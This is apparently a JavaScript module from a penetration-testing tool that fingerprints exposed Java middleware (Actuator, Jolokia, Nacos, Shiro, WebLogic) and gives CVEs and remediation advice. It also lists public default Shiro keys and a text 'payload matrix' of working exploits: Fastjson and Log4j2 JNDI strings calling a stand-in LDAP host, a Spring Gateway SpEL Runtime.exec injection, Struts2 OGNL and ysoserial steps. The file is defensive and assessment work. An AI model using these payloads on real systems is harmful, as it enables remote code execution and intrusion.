/**
 * Java 生态识别与只读验证（v4.1）
 *
 * 补的是 v4.0 最明显的短板：通用黑盒检查对 Java 中间件/框架几乎无感。
 * 这里不追求"一键 getshell"，而是把 Java 攻击面拆成三件可交付的事：
 *
 *   1. 指纹：Spring Boot / Spring Cloud Gateway / Actuator / Jolokia / Druid /
 *      Nacos / Shiro / Struts2 / Tomcat / WebLogic / H2 / Apollo / Sentinel…
 *      每条指纹都是"路径 + 可验证内容"，不是关键字扫一扫。
 *   2. 只读验证：Actuator 环境变量、heapdump、Gateway 路由、Jolokia MBean、
 *      Shiro rememberMe 存在性、Fastjson autoType 响应、Log4j2 行为指示。
 *      全部 GET/本域 POST，不写文件、不执行命令、不落地载荷。
 *   3. 载荷矩阵：给操作者一份"接下来在授权靶场里怎么证明"的文本清单
 *      （ysoserial / shiro_attack / JNDI / SpEL），本工具不代跑。
 *
 * 这一层不认识 probe.js（避免循环依赖）：只返回结构化命中，由 probe 转 Finding。
 */

const M = (type, value, extra = {}) => ({ type, value, ...extra })

/**
 * 指纹表。
 * matcher：status | word | regex | header | absent-header | length-gt
 * 每条都附 cve 与修复建议，命中后直接进报告，不需要再查资料。
 */
export const JAVA_FINGERPRINTS = [
  {
    id: 'spring-actuator-env',
    product: 'Spring Boot Actuator /env',
    severity: 'high',
    path: '/actuator/env',
    matchers: [M('status', 200), M('regex', '"(?:propertySources|activeProfiles|systemProperties)"')],
    cve: [],
    remediation: '关闭或鉴权 actuator 端点：management.endpoints.web.exposure.include 只留 health；生产禁用 env/heapdump。',
    tags: ['java', 'spring', 'exposure'],
  },
  {
    id: 'spring-actuator-heapdump',
    product: 'Spring Boot Actuator /heapdump',
    severity: 'critical',
    path: '/actuator/heapdump',
    matchers: [M('status', 200), M('regex', 'JAVA PROFILE')],
    cve: [],
    remediation: 'heapdump 里通常有数据库口令、会话 token、明文密钥；立即关闭端点并轮换所有凭据。',
    tags: ['java', 'spring', 'exposure'],
  },
  {
    id: 'spring-actuator-gateway',
    product: 'Spring Cloud Gateway 路由（CVE-2022-22947 面）',
    severity: 'critical',
    path: '/actuator/gateway/routes',
    matchers: [M('status', 200), M('regex', '"(?:route_id|uri|predicates)"')],
    cve: ['CVE-2022-22947'],
    remediation: '升级 Spring Cloud Gateway ≥ 3.1.1/3.0.7；关闭 gateway actuator 端点并启用鉴权。',
    tags: ['java', 'spring', 'rce'],
  },
  {
    id: 'jolokia-list',
    product: 'Jolokia JMX 代理',
    severity: 'critical',
    path: '/jolokia/list',
    matchers: [M('status', 200), M('regex', 'java\\.lang|"op"|MBean')],
    cve: ['CVE-2023-26476'],
    remediation: 'Jolokia 暴露等于 JMX 远程可写：关闭 /jolokia、启用认证或限制来源。',
    tags: ['java', 'jmx', 'rce'],
  },
  {
    id: 'druid-console',
    product: 'Druid 监控台',
    severity: 'medium',
    path: '/druid/index.html',
    matchers: [M('status', 200), M('word', 'druid')],
    cve: [],
    remediation: '为 Druid StatViewServlet 设置 loginUsername/loginPassword，或在网关层禁用 /druid/*。',
    tags: ['java', 'panel'],
  },
  {
    id: 'nacos-api',
    product: 'Nacos 配置中心',
    severity: 'high',
    path: '/nacos/v1/console/server/state',
    matchers: [M('status', 200), M('regex', '"?version"?\\s*[:=]')],
    cve: ['CVE-2021-29441'],
    remediation: '开启 Nacos 鉴权（nacos.core.auth.enabled）并升级到已修复版本；不要暴露 8848 到公网。',
    tags: ['java', 'nacos', 'exposure'],
  },
  {
    id: 'apollo-config',
    product: 'Apollo 配置中心',
    severity: 'high',
    path: '/services/config',
    matchers: [M('status', 200), M('regex', '"(?:appId|configs)"')],
    cve: [],
    remediation: 'Apollo portal/config 需要鉴权与来源限制；泄露的配置往往含数据库与第三方密钥。',
    tags: ['java', 'exposure'],
  },
  {
    id: 'sentinel-dashboard',
    product: 'Sentinel 控制台',
    severity: 'high',
    path: '/auth/login',
    matchers: [M('status', 200), M('word', 'sentinel')],
    cve: [],
    remediation: 'Sentinel dashboard 默认口令 sentinel/sentinel，务必修改并限制访问来源。',
    tags: ['java', 'panel'],
  },
  {
    id: 'h2-console',
    product: 'H2 Console',
    severity: 'high',
    path: '/h2-console',
    matchers: [M('status', 200), M('regex', 'h2-console|H2 Console')],
    cve: [],
    remediation: '生产禁用 spring.h2.console.enabled；该面板常可直连内存库并执行 SQL。',
    tags: ['java', 'panel'],
  },
  {
    id: 'tomcat-manager',
    product: 'Tomcat Manager',
    severity: 'high',
    path: '/manager/html',
    matchers: [M('status', 401), M('header', 'www-authenticate', 'tomcat')],
    cve: [],
    remediation: '删除 manager/host-manager 应用，或限制来源 IP 并设置强口令 + 锁定策略。',
    tags: ['java', 'tomcat', 'panel'],
  },
  {
    id: 'tomcat-examples',
    product: 'Tomcat 示例应用',
    severity: 'low',
    path: '/examples/servlets/servlet/HelloWorldExample',
    matchers: [M('status', 200), M('word', 'hello')],
    cve: [],
    remediation: '生产镜像里移除 webapps/examples 与 docs。',
    tags: ['java', 'tomcat'],
  },
  {
    id: 'weblogic-console',
    product: 'WebLogic 控制台',
    severity: 'high',
    path: '/console/login/LoginForm.jsp',
    matchers: [M('status', 200), M('regex', 'WebLogic|Oracle')],
    cve: ['CVE-2020-14882'],
    remediation: '控制台不要暴露；升级到最新 CPU 补丁，限制 /console 来源。',
    tags: ['java', 'weblogic', 'panel'],
  },
  {
    id: 'swagger2',
    product: 'Swagger 2 文档',
    severity: 'medium',
    path: '/v2/api-docs',
    matchers: [M('status', 200), M('regex', '"swagger"\\s*:\\s*"2')],
    cve: [],
    remediation: '生产关闭 springfox/knife4j 文档端点，或加鉴权。',
    tags: ['java', 'api', 'exposure'],
  },
  {
    id: 'swagger3',
    product: 'OpenAPI 3 文档',
    severity: 'medium',
    path: '/v3/api-docs',
    matchers: [M('status', 200), M('regex', '"openapi"\\s*:\\s*"3')],
    cve: [],
    remediation: '同 Swagger：关端点或加鉴权。',
    tags: ['java', 'api', 'exposure'],
  },
  {
    id: 'eureka-apps',
    product: 'Eureka 注册中心',
    severity: 'medium',
    path: '/eureka/apps',
    matchers: [M('status', 200), M('word', '<applications')],
    cve: [],
    remediation: 'Eureka 面板泄露内网服务拓扑；启用安全认证并限制来源。',
    tags: ['java', 'spring', 'exposure'],
  },
  {
    id: 'xxl-job',
    product: 'XXL-JOB 调度台',
    severity: 'high',
    path: '/xxl-job-admin/toLogin',
    matchers: [M('status', 200), M('regex', 'xxl-job|XXL-JOB')],
    cve: ['CVE-2020-23814'],
    remediation: '默认口令 admin/123456；改口令、开启 accessToken、限制来源。',
    tags: ['java', 'panel'],
  },
  {
    id: 'activemq-console',
    product: 'ActiveMQ 控制台',
    severity: 'high',
    path: '/admin/index.jsp',
    matchers: [M('status', 200), M('regex', 'ActiveMQ')],
    cve: ['CVE-2023-46604'],
    remediation: '升级 ActiveMQ ≥ 5.15.16/5.16.7/5.17.6/5.18.3；控制台加认证。',
    tags: ['java', 'mq', 'panel'],
  },
  {
    id: 'spring-boot-whitelabel',
    product: 'Spring Boot（Whitelabel 错误页）',
    severity: 'info',
    path: '/__peel_probe_404__',
    matchers: [M('status', 404), M('regex', 'Whitelabel Error Page|"timestamp".*"status":404')],
    cve: [],
    remediation: '自定义错误页，避免返回框架特征与技术栈信息。',
    tags: ['java', 'spring', 'fingerprint'],
  },
]

/** Shiro 公开默认 key（只做提示，不代跑；验证请用靶场里的 shiro_attack/ysoserial）。 */
export const SHIRO_DEFAULT_KEYS = [
  { key: 'kPH+bIxk5D2deZiIxcaaaA==', source: 'shiro 1.2.4 默认 / 大量教程' },
  { key: '2AvVhdsgUs0FSA3SDFAdag==', source: '常见弱 key（公开样本统计）' },
  { key: '3AvVhmFLUs0KTA3Kprsdag==', source: '常见弱 key' },
  { key: '4AvVhmFLUs0KTA3Kprsdag==', source: '常见弱 key' },
  { key: 'Z3JheS1zaGlyby1rZXk=', source: '社区公开 key' },
  { key: 'cmVtZW1iZXJNZQ==', source: 'rememberMe 字面量 key' },
  { key: 'fCq+/sbm4sVh8mGMkAy+ZQ==', source: '公开样本' },
  { key: 'MTIzNDU2Nzg5MGFiY2RlZg==', source: '1234567890abcdef 变体' },
  { key: 'bW9yZV9zZWNyZXRfa2V5', source: 'more_secret_key 变体' },
  { key: '6ZmI6I2j5Y+R5aSn5ZOlAA==', source: '社区公开 key' },
]

/** Java 专属链路的载荷矩阵（纯文本提示，工具自身不发送）。 */
export const JAVA_PAYLOAD_MATRIX = {
  shiro: [
    '# 1) 用已知 key 生成 rememberMe（在隔离靶场执行）',
    'java -jar ysoserial.jar CommonsBeanutils1 "CMD" | base64 -w0   # → PAYLOAD',
    'KEY=$(python3 -c "import base64,sys;print(base64.b64decode(sys.argv[1]).hex())" "<SHIRO_KEY>")',
    '# 2) 目标返回 rememberMe=deleteMe 说明 Shiro 存在；key 正确时通常不再回 deleteMe',
    'curl -H "Cookie: rememberMe=<AES_CBC(KEY, PAYLOAD)>" https://TARGET/',
  ],
  fastjson: [
    'POST /api  Content-Type: application/json',
    '{"@type":"java.net.Inet4Address","val":"OAST_DOMAIN"}            # DNS 侧确认',
    '{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://LDAP_HOST:1389/a","autoCommit":true}',
    '{"@type":"org.apache.xbean.propertyeditor.JndiConverter","asText":"ldap://LDAP_HOST:1389/a"}',
  ],
  log4j2: [
    '# 需要 LDAP/DNS 侧带外；本地 OAST 只收 HTTP，所以这里只做行为指示',
    "curl -H 'User-Agent: ${jndi:ldap://LDAP_HOST:1389/a}' https://TARGET/",
    "curl -H 'X-Api-Version: ${${lower:j}ndi:ldap://LDAP_HOST:1389/a}' https://TARGET/",
    "curl 'https://TARGET/?q=${jndi:dns://DNS_HOST/a}'",
  ],
  'spring-gateway': [
    '# CVE-2022-22947：路由 SpEL 注入（写操作，只在授权靶场做）',
    'POST /actuator/gateway/routes/x  {"predicates":[{"name":"Path","args":{"_genkey_0":"/x"}}],"filters":[{"name":"AddResponseHeader","args":{"_genkey_0":"X","_genkey_1":"#{T(java.lang.Runtime).getRuntime().exec(new String[]{\\"id\\"})}"}}],"uri":"http://example.test","order":0}',
    'POST /actuator/gateway/refresh',
  ],
  'struts2': [
    '# S2-045（Content-Type OGNL）/ S2-061 等：先用 .action 后缀确认 Struts2',
    "curl -H 'Content-Type: %{(#_=\"multipart/form-data\").(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS)...}' https://TARGET/",
    'curl https://TARGET/index.action',
  ],
  jolokia: [
    'GET /jolokia/list    → 看是否有 reloadByURL / createJNDIRealm 之类的可写 MBean',
    'GET /jolokia/exec/com.sun.management:type=DiagnosticCommand/jvmtiAgentLoad/<base64>',
  ],
}

const matcherHit = (m, res) => {
  const body = res.text || ''
  const headers = res.headers || {}
  switch (m.type) {
    case 'status':
      return res.status === m.value
    case 'word':
      return body.toLowerCase().includes(String(m.value).toLowerCase())
    case 'regex':
      try {
        return new RegExp(m.value, 'i').test(body)
      } catch {
        return false
      }
    case 'header':
      return String(headers[String(m.name || m.value).toLowerCase()] ?? '').toLowerCase().includes(String(m.value).toLowerCase())
    case 'absent-header':
      return headers[String(m.value).toLowerCase()] === undefined
    case 'length-gt':
      return body.length > Number(m.value)
    default:
      return false
  }
}

/** 单条指纹是否命中（导出便于测试）。 */
export function fingerprintHit(fp, res) {
  return (fp.matchers || []).every((m) => matcherHit(m, res))
}

function originOf(url) {
  try {
    const u = new URL(url)
    return `${u.protocol}//${u.host}`
  } catch {
    return String(url).replace(/\/+$/, '')
  }
}

async function safeGet(ctx, target, { timeoutMs = 8000 } = {}) {
  try {
    return await ctx.http.get(target, { timeoutMs })
  } catch (error) {
    if (error.code === 'SCOPE_DENIED') throw error
    return { status: 0, headers: {}, text: '', url: target, error: error.message, elapsedMs: 0 }
  }
}

/**
 * 主入口：识别 Java 栈 + 只读验证可达的攻击面。
 * 全程 GET / 本域小 POST，不写文件、不执行命令。
 */
export async function detectJavaStack(ctx, { url, maxPaths = 20, timeoutMs = 8000 } = {}) {
  const base = originOf(url)
  const started = Date.now()
  const hits = []
  const errors = []
  const tested = []

  for (const fp of JAVA_FINGERPRINTS) {
    if (tested.length >= maxPaths) break
    const target = `${base}${fp.path}`
    tested.push(fp.path)
    const res = await safeGet(ctx, target, { timeoutMs })
    if (res.error) {
      errors.push({ path: fp.path, error: res.error })
      continue
    }
    if (fingerprintHit(fp, res)) {
      hits.push({
        id: fp.id,
        product: fp.product,
        severity: fp.severity,
        path: fp.path,
        url: res.url || target,
        status: res.status,
        cve: fp.cve || [],
        remediation: fp.remediation,
        tags: fp.tags || ['java'],
        evidence: {
          matchers: fp.matchers.map((m) => `${m.type}:${String(m.value).slice(0, 40)}`),
          excerpt: String(res.text || '').replace(/\s+/g, ' ').slice(0, 200),
          headers: Object.fromEntries(
            Object.entries(res.headers || {}).filter(([k]) => /server|x-powered|content-type|www-authenticate|x-application-context/i.test(k)),
          ),
        },
      })
    }
  }

  // Shiro：发一个无法解密的 rememberMe，Shiro 会回 rememberMe=deleteMe
  let shiro = null
  try {
    const shiroRes = await ctx.http.request(base, {
      method: 'GET',
      headers: { Cookie: 'rememberMe=peelprobe' },
      timeoutMs,
    })
    const setCookie = String(shiroRes.headers?.['set-cookie'] || '')
    if (/rememberMe=deleteMe/i.test(setCookie)) {
      shiro = {
        present: true,
        evidence: { setCookie: setCookie.slice(0, 200) },
        next: '用 SHIRO_DEFAULT_KEYS 在隔离靶场验证 key（本工具不代跑反序列化）',
        keys: SHIRO_DEFAULT_KEYS,
      }
    }
  } catch (error) {
    if (error.code === 'SCOPE_DENIED') throw error
    errors.push({ path: 'GET / (shiro rememberMe)', error: error.message })
  }

  // Struts2：.action 后缀与根路径返回同一模板
  const actionProbe = await safeGet(ctx, `${base}/index.action`, { timeoutMs })
  const struts = actionProbe.status === 200 && /struts/i.test(String(actionProbe.text || '')) ? { present: true, status: actionProbe.status } : null

  // Fastjson：autoType 错误串是最稳的指纹
  let fastjson = null
  try {
    const res = await ctx.http.request(`${base}/`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ '@type': 'java.lang.AutoCloseable', x: 1 }),
      timeoutMs,
    })
    const text = String(res.text || '')
    if (/autoType is not support|com\.alibaba\.fastjson|JSONException|syntax error, expect/i.test(text)) {
      fastjson = {
        present: true,
        status: res.status,
        autotypeDisabled: /autoType is not support/i.test(text),
        excerpt: text.replace(/\s+/g, ' ').slice(0, 200),
      }
    }
  } catch (error) {
    if (error.code === 'SCOPE_DENIED') throw error
    errors.push({ path: 'POST / (fastjson)', error: error.message })
  }

  return {
    base,
    hits,
    shiro,
    struts,
    fastjson,
    tested: tested.length,
    errors,
    elapsedMs: Date.now() - started,
    limitations: [
      '本模块只做识别与只读验证；反序列化/OGNL/JNDI 的代码执行验证需在授权靶场用载荷矩阵单独进行。',
      'Log4j2 的 JNDI 链路需要 LDAP/DNS 侧带外，本地 OAST 仅支持 HTTP 回调，故只做行为指示。',
    ],
  }
}

/** 把识别结果压成一行摘要，给 CLI/报告用。 */
export function summarizeJava(result = {}) {
  const parts = [`java: fingerprints=${(result.hits || []).length} tested=${result.tested ?? 0}`]
  if (result.shiro?.present) parts.push('shiro=present')
  if (result.struts?.present) parts.push('struts2=present')
  if (result.fastjson?.present) parts.push(`fastjson=present(autoType=${result.fastjson.autotypeDisabled ? 'off' : 'on?'})`)
  return parts.join(' ')
}